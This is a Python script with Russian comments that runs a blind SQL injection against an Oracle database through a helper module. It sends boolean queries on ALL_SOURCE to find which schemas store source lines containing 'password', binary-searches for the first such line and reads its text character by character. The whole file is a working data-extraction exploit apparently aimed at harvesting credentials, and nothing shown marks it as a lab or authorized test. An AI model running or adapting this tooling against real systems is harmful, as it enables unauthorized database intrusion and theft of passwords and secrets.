"""Где в исходниках экземпляра лежит слово «password» и что это за строки.

Шаг 1 — установить владельца строк (SYS-словарь или бизнес-схема).
Шаг 2 — найти номера строк и прочитать их текст слепым каналом.

    python3 pass_src.py step1
    python3 pass_src.py step2
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
OUT = os.path.join(ROOT, 'data', 'grp', 'pass_src.json')
LOG = os.path.join(ROOT, 'data', 'grp', 'pass_src.log')


def log(msg):
    with open(LOG, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
    print(msg, flush=True)


def save(doc):
    with open(OUT, 'w', encoding='utf-8') as fh:
        json.dump(doc, fh, ensure_ascii=False, indent=1)


def load():
    if os.path.exists(OUT):
        with open(OUT, encoding='utf-8') as fh:
            return json.load(fh)
    return {}


NEEDLE = 'assword'
SHORT = 'assw'

STEP1 = [
    ('строк с «assword» во всех схемах',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % NEEDLE),
    ('разных владельцев',
     "(SELECT COUNT(DISTINCT OWNER) FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % NEEDLE),
    ('владелец SYS',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE OWNER='SYS' AND INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % NEEDLE),
    ('владелец содержит MNS',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(OWNER,'MNS')!=0 AND INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % NEEDLE),
    ('владелец содержит API',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(OWNER,'API')!=0 AND INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % NEEDLE),
    ('владелец содержит JDBC',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(OWNER,'JDBC')!=0 AND INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % NEEDLE),
    ('объект с именем PASSWORD',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'PASSWORD')!=0) BETWEEN 1 AND 999"),
    ('объект с именем USER',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'USER')!=0) BETWEEN 1 AND 999"),
    ('объект с именем JDBC',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'JDBC')!=0) BETWEEN 1 AND 999"),
    ('объект с именем PASS',
     "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(NAME,'PASS')!=0) BETWEEN 1 AND 999"),
]


def step1():
    doc = load()
    doc.setdefault('step1', {})
    started = time.time()
    pa.DEADLINE[0] = time.time() + 420

    def one(item):
        label, cond = item
        if not pa.fits(cond, 'or'):
            return label, 'не помещается'
        try:
            return label, bool(pa.oracle(cond, mode='or'))
        except Exception as exc:  # noqa: BLE001
            return label, 'ошибка: %s' % str(exc)[:60]

    with ThreadPoolExecutor(max_workers=6) as pool:
        for label, value in pool.map(one, STEP1):
            doc['step1'][label] = value
            log('  %-40s → %s' % (label, value))
    doc['step1Seconds'] = round(time.time() - started, 1)
    save(doc)

    # владелец: MIN(OWNER) по короткому маркеру
    expr = "(SELECT MIN(OWNER) FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0)" % SHORT
    if pa.fits("ASCII(SUBSTR(%s,1))=%d" % (expr, 65), 'or'):
        with ThreadPoolExecutor(max_workers=8) as pool:
            owner = pa.read_value(expr, pool, 'or', maxlen=40)
        doc['minOwner'] = owner
        log('  MIN(OWNER) по «assw»: %r' % owner)
        save(doc)
    else:
        log('  MIN(OWNER) не помещается в лимит поля')
    log('шаг 1 готов: запросов %d' % pa.STATS['requests'])


def step2():
    """Номера строк с «assword» и их текст."""
    doc = load()
    owner = doc.get('minOwner') or ''
    started = time.time()
    pa.DEADLINE[0] = time.time() + 900

    def line_count(k):
        cond = ("(SELECT COUNT(*) FROM ALL_SOURCE WHERE LINE BETWEEN 1 AND %d AND "
                "INSTR(TEXT,'%s')!=0) BETWEEN 1 AND 999" % (k, SHORT))
        if not pa.fits(cond, 'or'):
            raise ValueError('не помещается')
        return bool(pa.oracle(cond, mode='or'))

    # минимальная строка, где встречается маркер
    lo, hi = 1, 40000
    with ThreadPoolExecutor(max_workers=6) as pool:
        def probe(k):
            inventory_wait()
            return line_count(k)
        # последовательный двоичный поиск (предикат монотонен)
        while lo < hi:
            mid = (lo + hi) // 2
            if line_count(mid):
                hi = mid
            else:
                lo = mid + 1
    first = lo
    doc['firstLine'] = first
    log('  первая строка с маркером: %d' % first)
    save(doc)

    # читаем текст найденной строки (подстановка маркера снимает неоднозначность)
    inner = "(SELECT TEXT FROM ALL_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (first, SHORT)
    if not pa.fits("ASCII(SUBSTR(%s,1))=%d" % (inner, 65), 'or'):
        log('  текст строки не читается — длина условия')
        return
    with ThreadPoolExecutor(max_workers=8) as pool:
        text = pa.read_value(inner, pool, 'or', maxlen=200)
    doc['lineText'] = text
    log('  текст: %r' % text)
    doc['step2Seconds'] = round(time.time() - started, 1)
    save(doc)


def inventory_wait():
    import time as _t
    _t.sleep(0.2)


if __name__ == '__main__':
    if sys.argv[1] == 'step1':
        step1()
    else:
        step2()
